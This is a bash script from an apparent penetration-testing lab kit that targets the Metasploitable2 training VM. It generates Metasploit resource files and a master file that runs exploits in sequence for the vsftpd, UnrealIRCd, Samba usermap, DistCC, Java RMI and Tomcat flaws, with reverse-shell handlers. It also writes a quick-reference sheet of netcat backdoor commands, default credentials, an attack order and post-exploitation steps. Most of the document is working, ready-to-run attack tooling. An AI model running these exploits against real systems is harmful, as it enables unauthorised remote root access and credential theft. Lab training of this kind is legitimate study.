#!/bin/bash
#==============================================================================
# PHASE 3 - EXPLOITATION PREPARATION
#
# Description: Prepare exploitation tools and resource files
# Actions:
#   - Generate Metasploit resource files for each vulnerability
#   - Document exploitation methodology
#   - Prepare payloads (but DO NOT execute)
#   - Create handler configurations
#
# NOTE: This phase prepares but does NOT execute exploits
#==============================================================================

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "$SCRIPT_DIR/config.sh"

log_phase "3 - EXPLOITATION PREPARATION"

#------------------------------------------------------------------------------
# Verify Vulnerability Data Exists
#------------------------------------------------------------------------------
if [[ ! -f "$VULNS_DIR/vulnerability_summary.txt" ]]; then
    log_error "Vulnerability assessment not found. Run Phase 2 first."
    exit 1
fi

# Get local IP for reverse shells
LHOST=$(ip route get "$TARGET_IP" | awk '{print $5; exit}')
LPORT=4444

log_info "Local IP for callbacks: $LHOST"
log_info "Default listener port: $LPORT"

#------------------------------------------------------------------------------
# Create Metasploit Resource Files Directory
#------------------------------------------------------------------------------
mkdir -p "$EXPLOITS_DIR/resource_files"
mkdir -p "$EXPLOITS_DIR/payloads"
mkdir -p "$EXPLOITS_DIR/logs"

#------------------------------------------------------------------------------
# vsftpd 2.3.4 Backdoor (Port 21)
#------------------------------------------------------------------------------
log_info "Creating resource file for vsftpd 2.3.4 backdoor..."
cat > "$EXPLOITS_DIR/resource_files/01_vsftpd_backdoor.rc" << EOF
# vsftpd 2.3.4 Backdoor Exploit
# CVE-2011-2523
# Severity: CRITICAL
#
# This vulnerability exists because a malicious backdoor was added to the
# vsftpd 2.3.4 source code. Sending ":)" in the username triggers a shell
# on port 6200.

use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS $TARGET_IP
set RPORT 21
show options
# Uncomment to run: exploit
EOF

#------------------------------------------------------------------------------
# Samba Usermap Script (Ports 139/445)
#------------------------------------------------------------------------------
log_info "Creating resource file for Samba usermap_script..."
cat > "$EXPLOITS_DIR/resource_files/02_samba_usermap.rc" << EOF
# Samba "username map script" Command Execution
# CVE-2007-2447
# Severity: CRITICAL
#
# This module exploits a command execution vulnerability in Samba
# versions 3.0.20 through 3.0.25rc3.

use exploit/multi/samba/usermap_script
set RHOSTS $TARGET_IP
set LHOST $LHOST
set LPORT $LPORT
show options
# Uncomment to run: exploit
EOF

#------------------------------------------------------------------------------
# UnrealIRCd Backdoor (Port 6667)
#------------------------------------------------------------------------------
log_info "Creating resource file for UnrealIRCd backdoor..."
cat > "$EXPLOITS_DIR/resource_files/03_unrealircd_backdoor.rc" << EOF
# UnrealIRCd 3.2.8.1 Backdoor Command Execution
# CVE-2010-2075
# Severity: CRITICAL
#
# This module exploits a malicious backdoor that was added to the
# Unreal3.2.8.1.tar.gz archive.

use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS $TARGET_IP
set RPORT 6667
set LHOST $LHOST
set LPORT $((LPORT + 1))
show options
# Uncomment to run: exploit
EOF

#------------------------------------------------------------------------------
# DistCC Daemon (Port 3632)
#------------------------------------------------------------------------------
log_info "Creating resource file for DistCC exploit..."
cat > "$EXPLOITS_DIR/resource_files/04_distcc_exec.rc" << EOF
# DistCC Daemon Command Execution
# CVE-2004-2687
# Severity: CRITICAL
#
# This module uses the distributed compiler daemon service to execute
# commands. The daemon does not require authentication.

use exploit/unix/misc/distcc_exec
set RHOSTS $TARGET_IP
set RPORT 3632
set LHOST $LHOST
set LPORT $((LPORT + 2))
show options
# Uncomment to run: exploit
EOF

#------------------------------------------------------------------------------
# Java RMI Registry (Port 1099)
#------------------------------------------------------------------------------
log_info "Creating resource file for Java RMI exploit..."
cat > "$EXPLOITS_DIR/resource_files/05_java_rmi.rc" << EOF
# Java RMI Server Insecure Default Configuration
# Severity: HIGH
#
# This module exploits the default configuration of Java RMI Server
# to execute arbitrary code.

use exploit/multi/misc/java_rmi_server
set RHOSTS $TARGET_IP
set RPORT 1099
set LHOST $LHOST
set LPORT $((LPORT + 3))
show options
# Uncomment to run: exploit
EOF

#------------------------------------------------------------------------------
# Tomcat Manager (Port 8180)
#------------------------------------------------------------------------------
log_info "Creating resource file for Tomcat Manager..."
cat > "$EXPLOITS_DIR/resource_files/06_tomcat_mgr.rc" << EOF
# Apache Tomcat Manager Application Upload
# Severity: HIGH
#
# This module uploads a WAR file containing a jsp payload. Default
# Metasploitable2 credentials: tomcat/tomcat

use exploit/multi/http/tomcat_mgr_upload
set RHOSTS $TARGET_IP
set RPORT 8180
set HttpUsername tomcat
set HttpPassword tomcat
set LHOST $LHOST
set LPORT $((LPORT + 4))
show options
# Uncomment to run: exploit
EOF

#------------------------------------------------------------------------------
# PostgreSQL (Port 5432)
#------------------------------------------------------------------------------
log_info "Creating resource file for PostgreSQL..."
cat > "$EXPLOITS_DIR/resource_files/07_postgres_login.rc" << EOF
# PostgreSQL Login Utility
# Severity: HIGH
#
# This module attempts to authenticate to PostgreSQL.
# Default Metasploitable2 credentials: postgres/postgres

use auxiliary/scanner/postgres/postgres_login
set RHOSTS $TARGET_IP
set RPORT 5432
set USERNAME postgres
set PASSWORD postgres
show options
# Uncomment to run: run
EOF

#------------------------------------------------------------------------------
# MySQL (Port 3306)
#------------------------------------------------------------------------------
log_info "Creating resource file for MySQL..."
cat > "$EXPLOITS_DIR/resource_files/08_mysql_login.rc" << EOF
# MySQL Login Utility
# Severity: HIGH
#
# This module attempts to authenticate to MySQL.
# Default Metasploitable2: root with no password

use auxiliary/scanner/mysql/mysql_login
set RHOSTS $TARGET_IP
set RPORT 3306
set USERNAME root
set PASSWORD ""
set BLANK_PASSWORDS true
show options
# Uncomment to run: run
EOF

#------------------------------------------------------------------------------
# VNC (Port 5900)
#------------------------------------------------------------------------------
log_info "Creating resource file for VNC..."
cat > "$EXPLOITS_DIR/resource_files/09_vnc_login.rc" << EOF
# VNC Authentication Scanner
# Severity: MEDIUM
#
# This module attempts to authenticate to VNC.
# Default Metasploitable2 password: password

use auxiliary/scanner/vnc/vnc_login
set RHOSTS $TARGET_IP
set RPORT 5900
set PASSWORD password
show options
# Uncomment to run: run
EOF

#------------------------------------------------------------------------------
# Ingreslock Backdoor (Port 1524)
#------------------------------------------------------------------------------
log_info "Creating resource file for Ingreslock backdoor..."
cat > "$EXPLOITS_DIR/resource_files/10_ingreslock.rc" << EOF
# Ingreslock Backdoor
# Port 1524
# Severity: CRITICAL
#
# This is a simple bindshell listening on port 1524.
# Connect directly with: nc $TARGET_IP 1524

# No Metasploit module needed - direct netcat connection
# Command: nc $TARGET_IP 1524
EOF

#------------------------------------------------------------------------------
# R-Services (Ports 512-514)
#------------------------------------------------------------------------------
log_info "Creating resource file for R-Services..."
cat > "$EXPLOITS_DIR/resource_files/11_rservices.rc" << EOF
# R-Services (rexec, rlogin, rsh)
# Ports 512, 513, 514
# Severity: HIGH
#
# These legacy services often have weak authentication.

# rsh login attempt
use auxiliary/scanner/rservices/rsh_login
set RHOSTS $TARGET_IP
set RPORT 514
set USERNAME root
show options
# Uncomment to run: run
EOF

#------------------------------------------------------------------------------
# NFS (Port 2049)
#------------------------------------------------------------------------------
log_info "Creating resource file for NFS..."
cat > "$EXPLOITS_DIR/resource_files/12_nfs_mount.rc" << EOF
# NFS Share Enumeration
# Port 2049
# Severity: HIGH
#
# This module scans for NFS shares and attempts to mount them.

use auxiliary/scanner/nfs/nfsmount
set RHOSTS $TARGET_IP
show options
# Uncomment to run: run

# Manual mount command:
# showmount -e $TARGET_IP
# mount -t nfs $TARGET_IP:/ /mnt/nfs -o nolock
EOF

#------------------------------------------------------------------------------
# Create Master Exploit Resource File
#------------------------------------------------------------------------------
log_info "Creating master exploit resource file..."
cat > "$EXPLOITS_DIR/resource_files/00_master_exploit.rc" << EOF
# ============================================================================
# MASTER EXPLOIT RESOURCE FILE - Metasploitable2
# Target: $TARGET_IP
# Generated: $(date)
# ============================================================================
#
# USAGE: msfconsole -r 00_master_exploit.rc
#
# This file runs ALL exploits in sequence with handlers.
# Review individual resource files before running.
#
# ============================================================================

# Set global options
setg RHOSTS $TARGET_IP
setg LHOST $LHOST

# Initialize database
db_status

echo "=========================================="
echo "  Starting Metasploitable2 Exploitation"
echo "=========================================="

# 1. vsftpd Backdoor
echo "[1/6] Attempting vsftpd 2.3.4 backdoor..."
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS $TARGET_IP
set RPORT 21
exploit -j -z

# 2. Samba usermap_script
echo "[2/6] Attempting Samba usermap_script..."
use exploit/multi/samba/usermap_script
set RHOSTS $TARGET_IP
set LHOST $LHOST
set LPORT 4444
exploit -j -z

# 3. UnrealIRCd Backdoor
echo "[3/6] Attempting UnrealIRCd backdoor..."
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS $TARGET_IP
set RPORT 6667
set LHOST $LHOST
set LPORT 4445
exploit -j -z

# 4. DistCC
echo "[4/6] Attempting DistCC exec..."
use exploit/unix/misc/distcc_exec
set RHOSTS $TARGET_IP
set LHOST $LHOST
set LPORT 4446
exploit -j -z

# 5. Java RMI
echo "[5/6] Attempting Java RMI..."
use exploit/multi/misc/java_rmi_server
set RHOSTS $TARGET_IP
set LHOST $LHOST
set LPORT 4447
exploit -j -z

# 6. Tomcat Manager
echo "[6/6] Attempting Tomcat Manager upload..."
use exploit/multi/http/tomcat_mgr_upload
set RHOSTS $TARGET_IP
set RPORT 8180
set HttpUsername tomcat
set HttpPassword tomcat
set LHOST $LHOST
set LPORT 4448
exploit -j -z

# Show sessions
sleep 5
sessions -l

echo "=========================================="
echo "  Exploitation Complete - Check Sessions"
echo "=========================================="
EOF

#------------------------------------------------------------------------------
# Create Exploitation Methodology Documentation
#------------------------------------------------------------------------------
log_info "Creating exploitation methodology documentation..."
cat > "$EXPLOITS_DIR/exploitation_methodology.md" << EOF
# Exploitation Methodology - Metasploitable2

**Target:** $TARGET_IP
**Generated:** $(date)

## Overview

This document outlines the exploitation methodology for the identified vulnerabilities
on the Metasploitable2 target system.

---

## Critical Vulnerabilities (Immediate Shell Access)

### 1. vsftpd 2.3.4 Backdoor (Port 21)
- **CVE:** CVE-2011-2523
- **Impact:** Remote root shell
- **Method:** Send username containing ":)" triggers backdoor on port 6200
- **Metasploit:** \`exploit/unix/ftp/vsftpd_234_backdoor\`
- **Manual:** \`nc $TARGET_IP 21\` then send \`USER test:)\`

### 2. Samba usermap_script (Ports 139/445)
- **CVE:** CVE-2007-2447
- **Impact:** Remote root shell
- **Method:** Command injection via username field
- **Metasploit:** \`exploit/multi/samba/usermap_script\`

### 3. UnrealIRCd Backdoor (Port 6667)
- **CVE:** CVE-2010-2075
- **Impact:** Remote root shell
- **Method:** "AB" prefix triggers backdoor command execution
- **Metasploit:** \`exploit/unix/irc/unreal_ircd_3281_backdoor\`

### 4. DistCC Daemon (Port 3632)
- **CVE:** CVE-2004-2687
- **Impact:** Remote command execution (daemon user)
- **Method:** No authentication required for compilation requests
- **Metasploit:** \`exploit/unix/misc/distcc_exec\`

### 5. Ingreslock Backdoor (Port 1524)
- **CVE:** N/A (Intentional backdoor)
- **Impact:** Remote root shell
- **Method:** Direct connection
- **Manual:** \`nc $TARGET_IP 1524\`

---

## High Severity Vulnerabilities

### 6. Apache Tomcat Manager (Port 8180)
- **Credentials:** tomcat/tomcat
- **Impact:** Remote code execution via WAR upload
- **Metasploit:** \`exploit/multi/http/tomcat_mgr_upload\`

### 7. Java RMI Registry (Port 1099)
- **Impact:** Remote code execution
- **Metasploit:** \`exploit/multi/misc/java_rmi_server\`

### 8. PostgreSQL (Port 5432)
- **Credentials:** postgres/postgres
- **Impact:** Database access, potential file read/write

### 9. MySQL (Port 3306)
- **Credentials:** root (no password)
- **Impact:** Database access, potential privilege escalation

### 10. R-Services (Ports 512-514)
- **Impact:** Remote command execution with trusted hosts
- **Method:** rsh/rlogin/rexec without proper authentication

### 11. NFS Shares (Port 2049)
- **Impact:** Potential full filesystem access
- **Method:** Mount exported shares

---

## Recommended Attack Order

1. **Ingreslock (1524)** - Instant root shell, no exploit needed
2. **vsftpd (21)** - Quick, reliable root shell
3. **UnrealIRCd (6667)** - Reliable root shell
4. **Samba (139/445)** - Reliable root shell
5. **DistCC (3632)** - User-level shell (for privilege escalation practice)
6. **Tomcat (8180)** - Good for practicing web exploitation

---

## Post-Exploitation Goals

Once shell access is obtained:
1. Enumerate system information (\`uname -a\`, \`id\`, \`whoami\`)
2. Check for other users and sensitive files
3. Look for configuration files with credentials
4. Attempt privilege escalation if not root
5. Document all findings

---

## Safety Notes

- All exploitation should be contained to the lab environment
- Verify target IP before executing any exploits
- Maintain detailed logs of all actions
- Clean up any artifacts after testing
EOF

#------------------------------------------------------------------------------
# Create Quick Reference Card
#------------------------------------------------------------------------------
cat > "$EXPLOITS_DIR/quick_reference.txt" << EOF
================================================================================
QUICK REFERENCE - Metasploitable2 Exploitation
Target: $TARGET_IP | Local: $LHOST
================================================================================

INSTANT SHELLS (No Metasploit Required):
-----------------------------------------
Ingreslock:    nc $TARGET_IP 1524
                -> Immediate root shell

vsftpd Manual: telnet $TARGET_IP 21
               USER backdoored:)
               PASS anything
               -> Then connect: nc $TARGET_IP 6200

METASPLOIT ONE-LINERS:
----------------------
vsftpd:     msfconsole -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS $TARGET_IP; exploit"
Samba:      msfconsole -x "use exploit/multi/samba/usermap_script; set RHOSTS $TARGET_IP; set LHOST $LHOST; exploit"
UnrealIRCd: msfconsole -x "use exploit/unix/irc/unreal_ircd_3281_backdoor; set RHOSTS $TARGET_IP; set LHOST $LHOST; exploit"
DistCC:     msfconsole -x "use exploit/unix/misc/distcc_exec; set RHOSTS $TARGET_IP; set LHOST $LHOST; exploit"
Tomcat:     msfconsole -x "use exploit/multi/http/tomcat_mgr_upload; set RHOSTS $TARGET_IP; set RPORT 8180; set HttpUsername tomcat; set HttpPassword tomcat; set LHOST $LHOST; exploit"

DEFAULT CREDENTIALS:
--------------------
Tomcat:     tomcat / tomcat
PostgreSQL: postgres / postgres
MySQL:      root / (blank)
VNC:        password
SSH:        msfadmin / msfadmin

RESOURCE FILES:
---------------
Individual: $EXPLOITS_DIR/resource_files/01_*.rc through 12_*.rc
Master:     $EXPLOITS_DIR/resource_files/00_master_exploit.rc

Usage:      msfconsole -r <resource_file.rc>

================================================================================
EOF

log_success "Exploitation preparation complete"

#------------------------------------------------------------------------------
# Display Summary
#------------------------------------------------------------------------------
echo ""
echo -e "${CYAN}========================================${NC}"
echo -e "${CYAN}  EXPLOITATION PREPARATION COMPLETE${NC}"
echo -e "${CYAN}========================================${NC}"
echo ""
echo -e "${WHITE}Generated Files:${NC}"
echo "  - Resource files: $EXPLOITS_DIR/resource_files/"
echo "  - Methodology:    $EXPLOITS_DIR/exploitation_methodology.md"
echo "  - Quick Reference: $EXPLOITS_DIR/quick_reference.txt"
echo ""
echo -e "${YELLOW}IMPORTANT: Exploits have NOT been executed.${NC}"
echo -e "${YELLOW}Review the files and run Phase 4 when ready.${NC}"
echo ""
echo -e "${GREEN}Quick test (no Metasploit):${NC}"
echo "  nc $TARGET_IP 1524"
echo ""

log_audit "EXPLOIT PREP COMPLETE - Resource files generated for $(ls "$EXPLOITS_DIR/resource_files/"*.rc 2>/dev/null | wc -l) exploits"

exit 0
